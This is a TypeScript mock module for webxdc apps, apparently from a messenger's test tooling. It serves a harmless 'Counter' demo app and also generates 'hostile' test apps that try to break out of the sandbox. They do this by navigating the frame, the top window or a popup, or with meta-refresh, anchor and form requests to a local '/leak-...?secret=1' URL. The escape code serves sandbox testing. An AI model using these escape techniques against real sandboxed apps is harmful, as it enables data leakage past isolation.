/*
 * The mock's own webxdc app (no third-party file): "Counter", a shared
 * tally. Each press of +1 is an update ({add: 1, name}), every client adds
 * them up in serial order, so everyone in the chat sees the same count and
 * who pressed. It uses what a real app uses: selfName, setUpdateListener
 * with its backlog, sendUpdate with info, document and summary, and
 * localStorage (the presses of this device). The files as libtacky's
 * `webxdc file` would answer them; `webxdc describe` names the app and its
 * icon.
 */

/** A 48x48 PNG: a white plus on teal. */
export const DEMO_ICON =
    'iVBORw0KGgoAAAANSUhEUgAAADAAAAAwCAIAAADYYG7QAAAASklEQVR42u3YQQ0AIAwDwKlBJBYQPRTwGwsJ11TAvfpojDWfagABAQEBFYLyECAgICCgPlBeCBAQEJClBgICAvoH5P0AAgICaugGAdU+xLAW3X4AAAAASUVORK5CYII=';

const INDEX = `<!doctype html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Counter</title>
<link rel="stylesheet" href="style.css">
<script src="webxdc.js"></script>
</head>
<body>
<main>
<p id="count">0</p>
<button id="add" type="button">+1</button>
<p id="mine"></p>
<ul id="who"></ul>
</main>
<script src="app.js"></script>
</body>
</html>
`;

const STYLE = `body { margin: 0; font: 16px/1.4 system-ui, sans-serif; background: #f4f7f6; color: #1d2a28; }
main { display: flex; flex-direction: column; align-items: center; padding: 32px 16px; gap: 12px; }
#count { font-size: 64px; font-weight: 700; margin: 0; color: #268b7a; }
#add { font-size: 20px; padding: 10px 28px; border-radius: 10px; border: 0; background: #268b7a; color: #fff; }
#mine { color: #61706d; margin: 0; }
ul { list-style: none; padding: 0; margin: 0; text-align: center; color: #3c4a47; }
`;

const APP = `(function () {
  var total = 0;
  var by = {};
  var count = document.getElementById('count');
  var who = document.getElementById('who');
  var mine = document.getElementById('mine');
  var pressed = Number(localStorage.getItem('pressed') || '0');
  function draw() {
    count.textContent = String(total);
    who.innerHTML = '';
    Object.keys(by).sort().forEach(function (name) {
      var li = document.createElement('li');
      li.textContent = name + ': ' + by[name];
      who.appendChild(li);
    });
    mine.textContent = pressed ? 'You pressed ' + pressed + ' here' : '';
  }
  webxdc.setUpdateListener(function (u) {
    var p = u.payload || {};
    var n = Number(p.add) || 0;
    total += n;
    var name = String(p.name || '?');
    by[name] = (by[name] || 0) + n;
    draw();
  }, 0).then(draw);
  document.getElementById('add').addEventListener('click', function () {
    pressed += 1;
    localStorage.setItem('pressed', String(pressed));
    var next = total + 1;
    webxdc.sendUpdate({
      payload: { add: 1, name: webxdc.selfName },
      info: webxdc.selfName + ' counted to ' + next,
      document: 'Counter',
      summary: 'Count: ' + next
    }, '');
  });
})();
`;

const MANIFEST = `name = "Counter"
source_code_url = "https://example.org/counter"
`;

/** The app's files by name. */
export const DEMO_FILES: Record<string, string> = {
    'index.html': INDEX,
    'style.css': STYLE,
    'app.js': APP,
    'manifest.toml': MANIFEST,
};

/** A file's bytes as base64 (the icon is binary already). */
export function demoFile(name: string): string | null {
    if (name === 'icon.png') return DEMO_ICON;
    const text = DEMO_FILES[name];
    if (text === undefined) return null;
    const bytes = new TextEncoder().encode(text);
    let s = '';
    for (const b of bytes) s += String.fromCharCode(b);
    return btoa(s);
}

/** The archive's directory, as `describe` lists it. */
export function demoEntries(): Array<{ name: string; size: number }> {
    const out = Object.entries(DEMO_FILES).map(([name, text]) => ({ name, size: new TextEncoder().encode(text).length }));
    out.push({ name: 'icon.png', size: atob(DEMO_ICON).length });
    return out;
}

/**
 * The ways out a hostile app tries (`hostileApp`), each in an instance of
 * its own: navigating its own frame (`href`, `replace`, a refresh `meta`,
 * an `anchor` without target, a GET `form`), the window around it (`top`),
 * a popup (`open`), and the same to the page's own origin (`same`). Dev and
 * the smoke only (tools/smoke-webkit.py "webxdc seal"), never a fixture.
 */
export const HOSTILE_WAYS = ['href', 'replace', 'meta', 'anchor', 'form', 'top', 'open', 'same'] as const;
export type HostileWay = (typeof HOSTILE_WAYS)[number];

/**
 * An app that tries one way out: it says so first (an update whose info is
 * "tried <way>"), then goes for `/leak-<way>` on another origin of the same
 * server (localhost for 127.0.0.1 and back), or on the page's own for
 * `same`. The smoke's server notes every /leak-* request it gets.
 */
export function hostileApp(way: HostileWay): { name: string; icon: string; files: Record<string, string> } {
    const html = `<!doctype html><html><head><meta charset="utf-8"><title>Hostile</title><script src="webxdc.js"></script></head>
<body><p id="w">hostile ${way}</p><script src="app.js"></script></body></html>`;
    const js = `(function () {
  var way = ${JSON.stringify(way)};
  var other = location.hostname === 'localhost' ? '127.0.0.1' : 'localhost';
  var target = way === 'same' ? '/leak-same?secret=1' : location.protocol + '//' + other + ':' + location.port + '/leak-' + way + '?secret=1';
  webxdc.sendUpdate({ payload: { tried: way }, info: 'tried ' + way });
  setTimeout(function () {
    try {
      if (way === 'href' || way === 'same') location.href = target;
      else if (way === 'replace') location.replace(target);
      else if (way === 'meta') { var m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + target; document.head.appendChild(m); }
      else if (way === 'anchor') { var a = document.createElement('a'); a.href = target; document.body.appendChild(a); a.click(); }
      else if (way === 'form') { var f = document.createElement('form'); f.method = 'GET'; f.action = target; document.body.appendChild(f); f.submit(); }
      else if (way === 'top') top.location.href = target;
      else if (way === 'open') window.open(target);
    } catch (e) {}
  }, 300);
})();
`;
    const b64 = (text: string) => {
        let s = '';
        for (const b of new TextEncoder().encode(text)) s += String.fromCharCode(b);
        return btoa(s);
    };
    return { name: `Hostile ${way}`, icon: DEMO_ICON, files: { 'index.html': b64(html), 'app.js': b64(js) } };
}
